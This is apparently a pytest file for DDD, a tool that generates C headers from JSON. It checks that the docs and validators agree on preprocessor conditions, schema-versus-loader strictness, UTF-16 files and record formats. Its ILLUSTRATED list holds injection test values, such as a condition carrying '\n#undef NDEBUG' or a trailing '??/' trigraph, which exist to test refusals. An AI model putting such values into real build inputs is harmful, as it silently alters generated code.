    """6:M6 and 7:M14, pinned by claim in each home: a condition may end neither in a backslash
    nor in ``??/``, which a compiler reading trigraphs takes for one, since either splices the
    line after the ``#if`` into it; and it has to be an expression a preprocessor takes, read
    without the build's macros, both ways a build may read a trigraph and both ways it may read
    the words of ``<iso646.h>``."""

    @staticmethod
    def said(text: str | None) -> str:
        return flattened(text or "")

    @staticmethod
    def taken(condition: str) -> bool:
        """Whether a declaration may state ``condition``."""
        try:
            Declaration.model_validate(
                {
                    "scope": "output",
                    "condition": condition,
                    "definition": {
                        "name": "Value",
                        "kind": "measurement",
                        "datatype": "uint8",
                        "conversion": {},
                        "volatile": False,
                    },
                }
            )
        except ValidationError:
            return False
        return True

    def condition_bullet(self) -> str:
        return self.said(SPEC.split('- `"condition"` (optional):')[1].split('\n- `"')[0])

    def test_spec_3_refuses_a_trailing_trigraph(self) -> None:
        assert "**must not** end in `\\`, or in `??/`, which a compiler reading trigraphs" in (
            self.condition_bullet()
        )
        assert "takes for one (`schema`)" in self.condition_bullet()

    def test_spec_3_holds_a_condition_to_an_expression_a_preprocessor_takes(self) -> None:
        bullet = self.condition_bullet()
        assert "It **must** also be an expression a preprocessor takes (`schema`), or the" in (
            bullet
        )
        assert "compiler stops in a generated file: its parentheses balance, an operand stands" in (
            bullet
        )
        assert "at either end and on either side of every binary operator, no two operands" in (
            bullet
        )
        assert "stand side by side, `defined` takes one identifier, bare or in parentheses," in (
            bullet
        )
        assert "every token outside a macro's arguments is one an `#if` expression holds, and" in (
            bullet
        )
        assert "no character constant, string literal or header name is left open." in bullet
        assert "DDD expands no macro of the build's, so an identifier is an operand and one" in (
            bullet
        )
        assert "followed by `(` the call of a function-like macro, whose arguments may be any" in (
            bullet
        )
        assert "tokens that balance their parentheses; a character constant and" in bullet
        assert "`__has_include(<x.h>)` are taken as written." in bullet
        assert "The words `<iso646.h>` defines as operators - `and`, `or`, `not`, `bitand`," in (
            bullet
        )
        assert "`bitor`, `xor`, `compl`, `not_eq` and the assignments `and_eq`, `or_eq` and" in (
            bullet
        )
        assert "`xor_eq` - are read as those operators too, except as the identifier `defined`" in (
            bullet
        )
        assert (
            "A build reads trigraphs or does not, reads C23's digit separators in a number or"
            in (bullet)
        )
        assert (
            "does not, and includes `<iso646.h>` or does not, so the condition is read each of"
            in (bullet)
        )
        assert (
            "those ways, every one with every other, and refused only where no reading is an"
            in (bullet)
        )

    def test_the_component_page_refuses_a_trailing_trigraph(self) -> None:
        page = self.said(PAGES["docs/file_formats/component.rst"])
        assert "and so are ``#``, a trailing ``\\`` or ``??/``, and an expression no" in page
        assert "``??/`` is the same backslash to a compiler that reads trigraphs, as one does" in (
            page
        )
        assert "under ``-std=c11``, which replaces it before it joins any lines." in page

    def test_the_component_page_says_what_a_preprocessor_refuses(self) -> None:
        page = self.said(PAGES["docs/file_formats/component.rst"])
        assert "and an expression no preprocessor takes:" in page
        assert "An expression no preprocessor takes is refused because the compiler would" in page
        assert "otherwise stop on it in a generated header, at a line nobody wrote" in page
        assert (
            "parentheses that do not balance, an operator missing an operand on either side,"
            in (page)
        )
        assert (
            "``defined`` without its one identifier, two operands with nothing between them,"
            in (page)
        )
        assert "as in the last line above, a quote or a header name left open, or, outside a" in (
            page
        )
        assert "macro's arguments, a token no ``#if`` expression holds, such as ``=`` or a" in page
        assert (
            "DDD expands no macro of the build's: an identifier is an operand, ``FEATURE(2)``"
            in (page)
        )
        assert "is the call of a function-like macro whose arguments may be anything that" in page
        assert (
            "and a character constant and ``__has_include(<sensor.h>)`` are taken as written"
            in (page)
        )
        assert "The words ``<iso646.h>`` defines as operators - ``and``, ``or``, ``not``," in page
        assert "and the assignments ``and_eq``, ``or_eq`` and ``xor_eq``, which no ``#if``" in page
        assert (
            "are read as those operators too, except as the identifier ``defined`` takes, so"
            in (page)
        )
        assert "``defined(A) and not defined(B)`` is taken." in page
        assert "A macro of the build's own that stands for an operator is still read as the" in page
        assert "operand it is spelled like." in page
        assert "A build reads trigraphs or does not, reads C23's digit separators in a number" in (
            page
        )
        assert (
            "or does not, and includes ``<iso646.h>`` or does not, so a condition is read each"
            in (page)
        )
        assert "of those ways, every one with every other, and taken if any reading is an" in page
        assert (
            "``F(1'a')`` is the call of a number and a character constant to a build reading"
            in (page)
        )
        assert "no digit separators." in page
        assert "write ``&&``" not in page

    def test_the_component_page_s_examples_are_what_it_says(self) -> None:
        for condition in (
            "defined(FEATURE_X) && !defined(NO_FEATURE_X)",
            "FEATURE(2)",
            "__has_include(<sensor.h>)",
            "'A' == 65",
            "A ??! B",
            "'??/' != 0",
            "defined(A) and not defined(B)",
            "F(1'a')",
        ):
            assert self.taken(condition), condition
        for condition in ("A = 1", '"x" == A', "defined(FEAT_X) \\"):
            assert not self.taken(condition), condition

    def test_spec_3_and_the_page_say_what_the_reading_leaves_to_the_compiler(self) -> None:
        bullet = self.condition_bullet()
        assert "The reading is no full grammar, and some forms it takes are the compiler's to" in (
            bullet
        )
        assert "refuse: an unmatched `?` or `:`, a number that is no integer constant (`1e5`," in (
            bullet
        )
        assert "`08`), the empty character constant `''`, and a call of a macro the build does" in (
            bullet
        )
        assert "not define." in bullet
        page = self.said(PAGES["docs/file_formats/component.rst"])
        assert "The reading is no full grammar, and a compiler still refuses some forms it" in page
        assert (
            "takes: an unmatched ``?`` or ``:``, a number that is no integer constant, such as"
            in (page)
        )
        assert (
            "``1e5`` or ``08``, the empty character constant ``''``, and a call of a macro the"
            in (page)
        )
        assert "build does not define." in page
        for condition in ("A ? B", "A : B", "1e5 > 0", "08", "'' == 0", "G(1)"):
            assert self.taken(condition), condition

    ILLUSTRATED: ClassVar[list[str]] = [
        "defined(FEATURE_X)",
        "defined(A)\n#undef NDEBUG",
        "defined(B) /* sneaky */",
        "defined(C) ??/",
        "defined(D) defined(E)",
    ]
    """The conditions of the component page's ``cond.ddd.json``, one a build takes and then one
    of each refusal the page shows."""

    def test_the_component_page_shows_what_the_check_prints(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """The page's illustration of the refusals, run over a component stating them."""
        interface = [
            {
                "scope": "output",
                "condition": condition,
                "definition": {
                    "name": f"Value{index}",
                    "kind": "measurement",
                    "datatype": "uint8",
                    "conversion": {},
                    "volatile": False,
                },
            }
            for index, condition in enumerate(self.ILLUSTRATED)
        ]
        document = {"component": {"name": "Cond", "interface": interface}}
        (tmp_path / "cond.ddd.json").write_text(json.dumps(document), encoding="utf-8")
        monkeypatch.chdir(tmp_path)
        main(["check", "cond.ddd.json"])
        printed = capsys.readouterr()
        page = PAGES["docs/file_formats/component.rst"]
        shown = page.split("   $ ddd check cond.ddd.json\n")[1].split("\n\n")[0]
        assert [line.strip() for line in shown.splitlines()] == (
            printed.out + printed.err
        ).splitlines()

    def test_the_data_contracts_page_refuses_a_trailing_trigraph(self) -> None:
        page = self.said(PAGES["docs/data_contracts.rst"])
        assert "Nor may it end in ``\\``, or in ``??/``, which a compiler reading trigraphs" in (
            page
        )
        assert "takes for one: either splices the line after the ``#if`` into the condition." in (
            page
        )

    def test_the_data_contracts_page_says_a_preprocessor_has_to_take_it(self) -> None:
        page = self.said(PAGES["docs/data_contracts.rst"])
        assert "It has to be an expression a preprocessor takes, too, so that a mistake in it" in (
            page
        )
        assert "is reported where it is written rather than by a compiler, in a generated" in page

    def test_the_model_says_it(self) -> None:
        field = self.said(Declaration.model_fields["condition"].description)
        assert "cannot end in ``\\`` or in ``??/``, a backslash to a compiler that reads" in field
        assert "trigraphs, and cannot contain ``#``" in field
        assert "It has to be an expression a preprocessor takes, as well: its parentheses" in (
            field
        )
        assert "balance, an operand stands on either side of every binary operator," in field
        assert "``defined`` takes one identifier and no two operands stand side by side." in field
        assert "No macro is expanded, so an identifier is an operand and one followed by ``(``" in (
            field
        )
        assert "the call of a function-like macro, and a character constant and" in field
        assert (
            "``__has_include(<x.h>)`` are taken as written; ``and``, ``or``, ``not`` and the"
            in (field)
        )
        assert "other words ``<iso646.h>`` defines as operators are read as words and as those" in (
            field
        )
        assert "operators, as a build may include it or not." in field
        validator = self.said(Declaration._condition_is_a_single_expression.__doc__)
        assert (
            "and so does a trailing ``??/``, the trigraph C11 reads as a backslash before "
            "anything else"
        ) in validator
        assert "What is left has to be an expression a preprocessor takes, as" in validator
        assert ":func:`_condition_problem` reads one, or the compiler stops on it in a" in (
            validator
        )
        assert "generated header, at a line nobody wrote." in validator

    def test_the_reading_says_it(self) -> None:
        problem = self.said(component_module._condition_problem.__doc__)
        assert "What a preprocessor refuses in ``condition``, or ``None`` if it is an" in problem
        assert "A build reads trigraphs or does not - C11 does, its GNU dialects and C23 do" in (
            problem
        )
        assert "reads C23's digit separators or does not, and includes ``<iso646.h>`` or does" in (
            problem
        )
        assert "not, so the condition is read in all eight ways and refused only where no" in (
            problem
        )
        assert "``A ??! B`` is ``A | B`` to a build reading trigraphs, ``'??/'`` a character" in (
            problem
        )
        assert "constant to one reading none, ``F(1'a')`` the call of a number and a character" in (
            problem
        )
        assert "constant to one reading no digit separators, and ``A and B`` is ``A && B`` to" in (
            problem
        )
        assert "The problem said is the one of the condition as written, its numbers read as" in (
            problem
        )
        assert "C23 reads them; a condition that reading takes is read no further." in problem
        expression = self.said(component_module._expression_problem.__doc__)
        assert "What a preprocessor refuses in ``text``, read as written, or ``None``." in (
            expression
        )
        assert "A small reading rather than a grammar: the parentheses balance, an operand" in (
            expression
        )
        assert "stands at either end and on either side of every binary operator, ``defined``" in (
            expression
        )
        assert "takes one identifier, no two operands stand side by side, every token outside" in (
            expression
        )
        assert "a macro's arguments is one an ``#if`` expression holds, and nothing is left" in (
            expression
        )
        assert "No macro is expanded - but, with ``iso646``, the words of ``<iso646.h>``, each" in (
            expression
        )
        assert "the operator it stands for wherever the walk meets it, which is never as the" in (
            expression
        )
        assert "identifier ``defined`` takes - so an identifier is an operand, as it is to a" in (
            expression
        )
        assert "preprocessor that defines no macro of its name, and one followed by ``(`` is a" in (
            expression
        )
        assert "What it does not weigh - an unmatched ``?`` or ``:``, a number no integer" in (
            expression
        )
        assert (
            "constant spells, as ``1e5`` or ``08``, an empty character constant, the call of"
            in (expression)
        )
        assert "a name no build defines - a compiler still stops on." in expression
        tokens = self.said(component_module._tokens.__doc__)
        assert "up to a quote or a header name nothing closes, which no preprocessor reads" in (
            tokens
        )
        assert "A header name is read where a preprocessor reads one, in the parenthesis of" in (
            tokens
        )
        assert "but not in a macro's arguments - any other identifier's parenthesis - which" in (
            tokens
        )
        assert "are read as the rest of the line is." in tokens
        assert "With ``iso646``, a word ``<iso646.h>`` defines opens no macro's arguments, a" in (
            tokens
        )
        assert "build including the header reading an operator there; with ``separators``, a" in (
            tokens
        )
        assert "number runs on through C23's digit separators." in tokens
        defined = self.said(component_module._after_defined.__doc__)
        assert "after its identifier, bare or in parentheses, or nowhere." in defined
        call = self.said(component_module._after_call.__doc__)
        assert "a macro takes any tokens that balance their parentheses." in call

    def test_the_reading_s_vocabulary_says_it(self) -> None:
        source = flattened(Path(component_module.__file__ or "").read_text(encoding="utf-8"))
        assert "C11's nine trigraphs: what a compiler reading them puts for ``??`` and each of" in (
            source
        )
        assert "these, before it joins any lines." in source
        assert "A character of an identifier: a letter, a digit, an underscore, the dollar" in (
            source
        )
        assert "sign gcc takes, a universal character name, or any character past ASCII, of" in (
            source
        )
        assert "which a compiler refuses what is no letter." in source
        assert (
            "A number, keyed by whether it runs on through C23's digit separators or, as C11"
            in (source)
        )
        assert "reads one, ends at a quote, which then opens a character constant." in source
        assert "One token of a condition, or the spaces between two, keyed as :data:`_NUMBERS`" in (
            source
        )
        assert "is. A number runs through the letters and digits after its first; a quote" in (
            source
        )
        assert "nothing closes is a punctuator of its own, as is any other character." in source
        assert "The operators whose parenthesis holds a header name, which runs to its ``>``" in (
            source
        )
        assert 'or its closing ``"`` whatever it holds between.' in source
        assert "The punctuators that can only start an operand: before one, an operator is" in (
            source
        )
        assert "The operator ``<iso646.h>`` defines each of these words to, which a build" in (
            source
        )
        assert "including it reads in its place - the three assignments among them operators" in (
            source
        )
        assert "no ``#if`` takes." in source


def _component_document(definition: dict[str, Any]) -> dict[str, Any]:
    return {"component": {"name": "C", "interface": [{"scope": "local", "definition": definition}]}}


def _measurement(**keys: Any) -> dict[str, Any]:
    definition: dict[str, Any] = {
        "name": "V",
        "kind": "measurement",
        "datatype": "uint8",
        "conversion": {},
        "volatile": False,
    }
    definition.update(keys)
    return definition


def _the_schema_accepts(kind: str, document: dict[str, Any]) -> bool:
    from ddd.cli import schema_text

    validator = jsonschema.Draft202012Validator(json.loads(schema_text(kind)))
    return validator.is_valid(document)


def _the_loader_accepts(kind: str, document: dict[str, Any]) -> bool:
    from ddd.models import ComponentFile, TypesFile

    model = {"component": ComponentFile, "types": TypesFile}[kind]
    try:
        model.model_validate(document)
    except ValidationError:
        return False
    return True


class TestTheSchemaIsNotTheLoadersVerdict:
    """6:M9, 6:M10 and decision 6.1: each page that says how the published schema and the loader
    stand to each other says it as it is, neither is the stricter throughout, and the loader's
    residue over the schema is named as deferred, with its keys."""

    @pytest.mark.parametrize(
        "keys",
        [
            {"typename": "T_t"},
            {"conversion": {"kind": "linear", "factor": 0}},
        ],
        ids=["datatype beside typename", "a factor of zero"],
    )
    def test_the_schema_accepts_what_the_loader_refuses(self, keys: dict[str, Any]) -> None:
        document = _component_document(_measurement(**keys))
        assert _the_schema_accepts("component", document)
        assert not _the_loader_accepts("component", document)

    @pytest.mark.parametrize("spelling", [0, 1, 0.0, "1", "no", "true"])
    @pytest.mark.parametrize("where", ["volatile", "export"])
    def test_the_loader_reads_a_boolean_the_schema_refuses(self, where: str, spelling: Any) -> None:
        keys = {"volatile": spelling} if where == "volatile" else {"a2l": {"export": spelling}}
        document = _component_document(_measurement(**keys))
        assert not _the_schema_accepts("component", document)
        assert _the_loader_accepts("component", document)

    @pytest.mark.parametrize("spelling", [True, "1", "1.5", "1_000"])
    @pytest.mark.parametrize("where", ["factor", "offset", "min", "max"])
    def test_the_loader_reads_a_number_the_schema_refuses(self, where: str, spelling: Any) -> None:
        if where in ("factor", "offset"):
            keys = {"conversion": {"kind": "linear", where: spelling}}
        else:
            keys = {"limits": {"min": 0, "max": 100000, where: spelling}}
        document = _component_document(_measurement(**keys))
        assert not _the_schema_accepts("component", document)
        assert _the_loader_accepts("component", document)

    @pytest.mark.parametrize("spelling", [True, "1"])
    def test_the_loader_reads_a_bit_count_the_schema_refuses(self, spelling: Any) -> None:
        member = {"name": "f", "member": "bits", "datatype": "uint8", "bits": spelling}
        member["conversion"] = {"kind": "identity"}
        document = {"types": [{"type": "struct", "name": "S_t", "members": [member]}]}
        assert not _the_schema_accepts("types", document)
        assert _the_loader_accepts("types", document)

    def test_a_key_that_is_strict_in_the_loader_is_strict_in_the_schema(self) -> None:
        document = _component_document(_measurement(dimensions=["4"]))
        assert not _the_schema_accepts("component", document)
        assert not _the_loader_accepts("component", document)

    def test_the_pages_say_which_way_each_is_stricter(self) -> None:
        index = flattened(PAGES["docs/file_formats/index.rst"])
        for claim in (
            "The schema and the loader are not the same check, and each is stricter than the "
            "other somewhere.",
            "Some rules cannot be expressed as a constraint",
            "The keys of an ``extensions`` block are held to the spelling of a plugin name by the "
            "schema as by the loader, as ``propertyNames``",
            "Some a constraint could state and the schema does not: that exactly one of "
            "``datatype`` and ``typename`` is stated, that a ``factor`` is not zero.",
            "The other way round, the loader reads what the schema refuses, for the keys below.",
            'a boolean ``volatile`` or ``a2l`` ``export`` written as ``0``, ``1``, ``"no"`` or '
            '``"true"``; a number written as a string or as ``true``, in ``factor``, '
            "``offset``, ``limits`` ``min`` and ``max``, or in ``bits``, where ``true`` is a "
            "field of one bit.",
            "This is known and deferred, as it has been",
        ):
            assert claim in index, claim
        contracts = flattened(PAGES["docs/data_contracts.rst"])
        assert "never disagree" not in contracts
        assert (
            "Derived is not the same as equal: a schema can state a type, a pattern and a "
            "range, not every rule the models hold, so it accepts a few files the loader "
            "refuses, and the loader reads a few values the schema refuses"
        ) in contracts

    def test_the_spec_says_it_and_names_the_deferred_keys(self) -> None:
        spec = flattened(SPEC)
        for claim in (
            "The schema is not the loader's verdict, and neither is the stricter throughout: "
            "it does not state every rule the models hold",
            "a declaration stating both `datatype` and `typename`, a `factor` of zero",
            "it publishes the keys of an `extensions` block as `propertyNames`, as the loader "
            "holds them",
            "the loader reads a few values the schema refuses, and that is deferred: `volatile` "
            'and `a2l.export` as `0`, `1`, `0.0`, `"1"`, `"no"` or `"true"`, a `factor`, '
            "an `offset` or a limit's `min` or `max` as `true` or a string, and `bits` as "
            '`true` or `"1"`.',
        ):
            assert claim in spec, claim

    def test_the_generator_says_it_and_no_longer_says_they_cannot_disagree(self) -> None:
        from ddd.models import schema as schema_module

        source = flattened(inspect.getdoc(schema_module.PublishedSchema) or "")
        assert "cannot disagree" not in source
        assert (
            "The schema is the looser where it states no rule the models hold, such as the "
            "exactly one of ``datatype`` and ``typename``, and the loader is the looser where "
            "it still reads a boolean or a number the schema refuses"
        ) in source


class TestAnExtensionsKeyIsRefusedWhereTheEditorShowsIt:
    """6:M9: ``patternProperties`` alone lets a key it does not match through, so a block named
    ``Bad-Name`` validated in an editor and was ``schema`` to the loader."""

    @staticmethod
    def blocks(node: Any) -> list[dict[str, Any]]:
        found: list[dict[str, Any]] = []
        if isinstance(node, dict):
            extensions = node.get("properties", {}).get("extensions")
            if isinstance(extensions, dict):
                found.append(extensions)
            for value in node.values():
                found.extend(TestAnExtensionsKeyIsRefusedWhereTheEditorShowsIt.blocks(value))
        elif isinstance(node, list):
            for value in node:
                found.extend(TestAnExtensionsKeyIsRefusedWhereTheEditorShowsIt.blocks(value))
        return found

    @pytest.mark.parametrize("kind", ["project", "component"])
    def test_every_block_publishes_its_keys_as_property_names(self, kind: str) -> None:
        from ddd.cli import schema_text
        from ddd.names import PLUGIN_NAME_PATTERN

        blocks = self.blocks(json.loads(schema_text(kind)))
        assert blocks
        for block in blocks:
            assert block["propertyNames"] == {"pattern": PLUGIN_NAME_PATTERN}
            assert PLUGIN_NAME_PATTERN in block["patternProperties"]

    def test_the_shipped_schemas_say_so_too(self) -> None:
        for kind in ("project", "component"):
            shipped = json.loads((ROOT / "schemas" / f"ddd_{kind}.schema.json").read_text("utf-8"))
            assert all("propertyNames" in block for block in self.blocks(shipped))

    def test_a_block_named_badly_is_refused_by_the_schema_as_by_the_loader(self) -> None:
        bad = _component_document(_measurement(extensions={"Bad-Name": {}}))
        good = _component_document(_measurement(extensions={"layout": {}}))
        assert not _the_schema_accepts("component", bad)
        assert not _the_loader_accepts("component", bad)
        assert _the_schema_accepts("component", good)
        assert _the_loader_accepts("component", good)
        project = {"project": {"name": "P", "extensions": {"Bad-Name": {}}}}
        assert not _the_schema_accepts("project", project)
        from ddd.models import ProjectFile

        with pytest.raises(ValidationError):
            ProjectFile.model_validate(project)


class TestADescriptionOfAScalarOrExternalTypeIsForTheReaderOfTheFile:
    """6:M8: the description of a scalar or an external type reaches no generated file, and is
    published as documentation for the reader of the file, not as offered to the c templates."""

    MARKERS: ClassVar[dict[str, str]] = {
        "scalar": "SCALARTYPEDESC",
        "external": "EXTERNALTYPEDESC",
        "struct": "STRUCTTYPEDESC",
    }

    def test_no_file_generate_all_writes_carries_it_and_a_structure_s_is_carried(
        self, tmp_path: Path
    ) -> None:
        types = [
            {
                "type": "scalar",
                "name": "Speed_t",
                "description": self.MARKERS["scalar"],
                "datatype": "uint16",
                "conversion": {"kind": "identity"},
            },
            {
                "type": "external",
                "name": "Driver_t",
                "description": self.MARKERS["external"],
                "header": "driver.h",
            },
            {
                "type": "struct",
                "name": "Sample_t",
                "description": self.MARKERS["struct"],
                "members": [
                    {"name": "speed", "member": "value", "typename": "Speed_t"},
                    {"name": "driver", "member": "value", "typename": "Driver_t"},
                ],
            },
        ]
        definitions = [
            {"name": "Rpm", "kind": "measurement", "typename": "Speed_t", "volatile": True},
            {"name": "Latest", "kind": "measurement", "typename": "Sample_t", "volatile": True},
        ]
        (tmp_path / "types.ddd.json").write_text(json.dumps({"types": types}), encoding="utf-8")
        interface = [{"scope": "local", "definition": d} for d in definitions]
        (tmp_path / "a.ddd.json").write_text(
            json.dumps({"component": {"name": "A", "interface": interface}}), encoding="utf-8"
        )
        (tmp_path / "p.ddd.json").write_text(
            json.dumps({"project": {"name": "P", "includes": ["types.ddd.json", "a.ddd.json"]}}),
            encoding="utf-8",
        )
        templates = example_template_directory()
        assert templates is not None
        output = tmp_path / "gen"
        arguments = ["generate", "all", str(tmp_path / "p.ddd.json"), "-o", str(output)]
        arguments += ["-t", str(templates), "--dictionary", str(output / "P.dictionary.json")]
        assert main(arguments) == EXIT_OK
        written = {path: path.read_text(encoding="utf-8") for path in output.rglob("*.*")}
        assert any(path.name == "P.dictionary.json" for path in written)
        carried = {
            marker
            for text in written.values()
            for marker in self.MARKERS.values()
            if marker in text
        }
        assert carried == {self.MARKERS["struct"]}

    def test_the_models_and_both_schemas_say_so(self) -> None:
        from ddd.cli import schema_text
        from ddd.models import ExternalType

        said = (
            "Free text describing what the type is: documentation for the reader of this file."
            "\n\nThe editor's hover shows it. No file that ``generate`` writes carries it, "
            "because a scalar or external type has no typedef."
        )
        for model in (ScalarType, ExternalType):
            assert flattened(model.model_fields["description"].description or "") == flattened(said)
        for kind in ("types", "component"):
            descriptions = {
                flattened(node["description"])
                for node in self.nodes(json.loads(schema_text(kind)))
                if isinstance(node.get("description"), str)
                and node["description"].startswith("Free text describing what the type is")
            }
            assert descriptions == {flattened(said)}
        shipped = (ROOT / "schemas" / "ddd_types.schema.json").read_text(encoding="utf-8")
        assert "describing what the type is, offered to the c templates" not in shipped

    @staticmethod
    def nodes(node: Any) -> list[dict[str, Any]]:
        found: list[dict[str, Any]] = []
        if isinstance(node, dict):
            found.append(node)
            for value in node.values():
                found.extend(
                    TestADescriptionOfAScalarOrExternalTypeIsForTheReaderOfTheFile.nodes(value)
                )
        elif isinstance(node, list):
            for value in node:
                found.extend(
                    TestADescriptionOfAScalarOrExternalTypeIsForTheReaderOfTheFile.nodes(value)
                )
        return found

    def test_the_types_page_says_so(self) -> None:
        assert (
            "Free text saying what the type *is*: documentation for the reader of this file. The "
            "editor's hover shows it, and no generated file carries it, a scalar type having no "
            "typedef."
        ) in flattened(PAGES["docs/file_formats/types.rst"])


class TestAFileWindowsPowerShellRedirectedIsSaidToBeRefused:
    """6:M12: the byte order mark Windows PowerShell 5.1's ``>`` puts in front of a file is
    UTF-16's, and the file is not utf-8: it is refused, where the pages said a mark that
    PowerShell redirection put there was accepted."""

    def test_a_utf_8_mark_is_read_and_a_utf_16_file_is_refused(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        text = json.dumps({"project": {"name": "P"}})
        (tmp_path / "bom.ddd.json").write_bytes(b"\xef\xbb\xbf" + text.encode("utf-8"))
        (tmp_path / "redirected.ddd.json").write_bytes(b"\xff\xfe" + text.encode("utf-16-le"))
        assert main(["check", str(tmp_path / "bom.ddd.json")]) == EXIT_OK
        capsys.readouterr()
        assert main(["check", str(tmp_path / "redirected.ddd.json")]) == 1
        said = capsys.readouterr().err
        assert "is not valid utf-8" in said
        assert "DDD description files are utf-8" in said

    def test_the_pages_the_spec_and_the_loader_say_so(self) -> None:
        index = flattened(PAGES["docs/file_formats/index.rst"])
        assert (
            "A UTF-8 byte order mark in front of the file is accepted, on the other hand, since "
            "it is what several Windows editors put there and the file is otherwise perfectly "
            "good json. What Windows PowerShell 5.1's ``>`` puts there is another mark, UTF-16's, "
            "and the file is no utf-8 at all: it is refused, naming the file, and a command that "
            "writes a file, such as ``ddd dump``, writes it with ``-o`` instead."
        ) in index
        assert "and PowerShell redirection put there" not in index
        dictionary = flattened(PAGES["docs/data_dictionary.rst"])
        for claim in (
            "The redirection is the bash spelling. In Windows PowerShell 5.1 a ``>`` re-encodes "
            "what it writes as UTF-16 with a byte order mark, which no description file may be: "
            "``ddd compare`` refuses the file, naming it, and a script writes it with ``-o`` "
            "instead",
            "a redirection leaves the bytes to the shell, which is UTF-16 in Windows PowerShell "
            "5.1, and empties the file before the tool has even started.",
        ):
            assert claim in dictionary, claim
        assert (
            "A file Windows PowerShell 5.1's `>` wrote is UTF-16, with its own mark, and is "
            "refused as any file that is not UTF-8 text is; `ddd dump -o FILE` writes the file "
            "itself, as UTF-8."
        ) in flattened(SPEC)
        read = flattened(inspect.getdoc(loading_module._text_of) or "")
        assert "PowerShell redirection put in front of a file" not in read
        assert (
            "Windows PowerShell 5.1's redirection puts UTF-16's mark there and writes UTF-16, "
            "which is no utf-8: it is refused, as any file that is not utf-8 is."
        ) in read


class TestABuildRecordSFormatIsAWholeNumberOfAtLeastOne:
    """6:M13: the last of its sentences, a record's ``format``, declined where it is no format."""

    def test_the_spec_and_the_page_say_what_is_declined(self) -> None:
        assert (
            "Its `format` key is what a reader checks instead: a whole number of at least 1, so "
            'that `0`, `-1`, `"1"` and `true` are no format, and a record it does not '
            "understand, those included, is one it declines rather than misreads."
        ) in flattened(SPEC)
        assert (
            "The ``format`` of a record is a whole number of at least 1: a record stating ``0``, "
            '``-1``, ``"1"`` or ``true`` there is declined, skipped as any record this version '
            "cannot validate is, and not read as a record of format 1. The CMake module writes "
            "none of them."
        ) in flattened(PAGES["docs/build_integration.rst"])

    def test_the_model_says_it(self) -> None:
        from ddd.build_info import BuildInfo

        said = flattened(BuildInfo.model_fields["format"].description or "")
        assert (
            'A whole number of at least 1, as the dictionary\'s is: ``0``, ``-1``, ``"1"`` and '
            "``true`` are no format, and a record stating one is declined rather than read as a "
            "record of format 1."
        ) in said


class TestTheSmallSentencesThatHadDrifted:
    """6:M13: the format pattern as the message says it, the seven kinds of the diagram, the
    raster pattern, the nesting a chain of structures reports, the dictionary's conversion and
    member storage, an empty vocabulary file, and a transcript's ``info[missing-id]``."""

    def test_the_pages_quote_the_patterns_the_models_hold(self) -> None:
        contracts = PAGES["docs/data_contracts.rst"]
        assert f"``{common_module.A2L_FORMAT_PATTERN}``" in contracts
        assert f"``{common_module.RASTER_NAME_PATTERN}``" in contracts
        assert (
            common_module.A2L_FORMAT_PATTERN in PAGES["docs/file_formats/variable_definition.rst"]
        )
        assert r"^%\d*\.\d+$" not in "".join(PAGES.values())
        assert r"``^\S+$``" not in contracts

    def test_the_diagram_draws_every_kind_of_description_file(self) -> None:
        contracts = PAGES["docs/data_contracts.rst"]
        diagram = contracts[contracts.index(".. uml::") : contracts.index("The data dictionary on")]
        for model in (
            "ProjectFile",
            "ComponentFile",
            "TypesFile",
            "UnitsFile",
            "SectionsFile",
            "ConstantsFile",
            "RastersFile",
        ):
            assert f'rectangle "{model}\\n(*.ddd.json)"' in diagram, model
        assert len(FILE_KINDS) == 7
        assert diagram.count("--> loader") == 7

    @staticmethod
    def chain(directory: Path, *, nesting: str) -> str:
        """Sixty five structures: each nesting the one declared before it, or the one after."""
        types = []
        for number in range(1, 66):
            inner = number - 1 if nesting == "previous" else number + 1
            member: dict[str, Any] = {"name": "m", "member": "value"}
            if 1 <= inner <= 65:
                member["typename"] = f"T{inner}_t"
            else:
                member |= {"datatype": "uint8", "conversion": {"kind": "identity"}}
            types.append({"type": "struct", "name": f"T{number}_t", "members": [member]})
        (directory / "types.ddd.json").write_text(json.dumps({"types": types}), encoding="utf-8")
        (directory / "project.ddd.json").write_text(
            json.dumps({"project": {"name": "P", "includes": ["types.ddd.json"]}}), encoding="utf-8"
        )
        return str(directory / "project.ddd.json")

    def test_a_chain_reports_the_last_structure_where_each_nests_the_one_before(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        assert main(["check", self.chain(tmp_path, nesting="previous")]) == 1
        said = capsys.readouterr().err
        assert "types[64]: error[schema]: structure 'T65_t' nests 65 levels deep" in said
        page = flattened(PAGES["docs/file_formats/types.rst"])
        assert "each nesting the one before it: T65_t holds T64_t" in page
        assert "each nesting the next" not in page

    def test_each_nesting_the_next_is_reported_at_the_first_which_is_what_the_page_does_not_show(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        assert main(["check", self.chain(tmp_path, nesting="next")]) == 1
        assert "types[0]: error[schema]: structure 'T1_t' nests 65 levels deep" in (
            capsys.readouterr().err
        )

    def test_the_dictionary_says_what_a_conversion_and_a_member_s_storage_are(self) -> None:
        from ddd.cli import schema_text

        dictionary = json.loads(schema_text("dictionary"))
        said = {
            flattened(node["description"])
            for node in TestADescriptionOfAScalarOrExternalTypeIsForTheReaderOfTheFile.nodes(
                dictionary
            )
            if isinstance(node.get("description"), str)
        }
        assert not any("or the identity when none was given" in text for text in said)
        assert (
            "Always present: the conversion the declaration states, as a base ``datatype`` needs "
            "one."
        ) in said
        assert (
            "Always present: the conversion the member states, or the one of the scalar type it "
            "names."
        ) in said
        assert not any(text.endswith("``null`` when it names a declared type.") for text in said)
        assert any(
            text.startswith(
                "Storage of the member: a base one it states, or the one of the "
                "scalar type it names."
            )
            and "``null`` when it names a structure or an external type." in text
            for text in said
        )

    @pytest.mark.parametrize(
        ("kind", "page"),
        [
            ("sections", "sections"),
            ("types", "types"),
            ("constants", "constants"),
            ("rasters", "rasters"),
            ("units", "units"),
        ],
    )
    def test_a_file_declaring_nothing_loads_and_its_page_says_so(
        self, kind: str, page: str, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ) -> None:
        (tmp_path / "empty.ddd.json").write_text(json.dumps({kind: []}), encoding="utf-8")
        (tmp_path / "p.ddd.json").write_text(
            json.dumps({"project": {"name": "P", "includes": ["empty.ddd.json"]}}), encoding="utf-8"
        )
        assert main(["check", str(tmp_path / "p.ddd.json")]) == EXIT_OK
